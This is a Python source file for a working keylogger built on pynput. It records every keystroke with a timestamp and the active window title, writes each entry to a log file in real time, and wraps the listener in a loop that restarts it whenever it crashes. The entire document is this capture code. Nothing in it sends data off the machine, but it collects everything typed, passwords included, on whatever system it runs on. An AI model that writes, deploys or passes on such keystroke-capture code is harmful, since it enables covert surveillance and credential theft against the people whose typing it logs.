from pynput import keyboard
from datetime import datetime
from config import LOG_FILE, DATE_FORMAT
from utils import get_active_window

def write_log(data):
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(data)
        f.flush()   # 🔥 ensures real-time write

def format_key(key):
    try:
        return key.char
    except AttributeError:
        return f"[{key.name}]"

def on_press(key):
    print("Pressed:", key)   # 🔍 debug (remove later)

    timestamp = datetime.now().strftime(DATE_FORMAT)
    window = get_active_window()
    key_str = format_key(key)

    log_entry = f"{timestamp} | {window} | {key_str}\n"
    write_log(log_entry)

def start_logger():
    print("[INFO] Logger started...")

    while True:   # 🔥 auto-restart if it crashes
        try:
            with keyboard.Listener(on_press=on_press) as listener:
                listener.join()
        except Exception as e:
            print("[ERROR] Listener crashed:", e)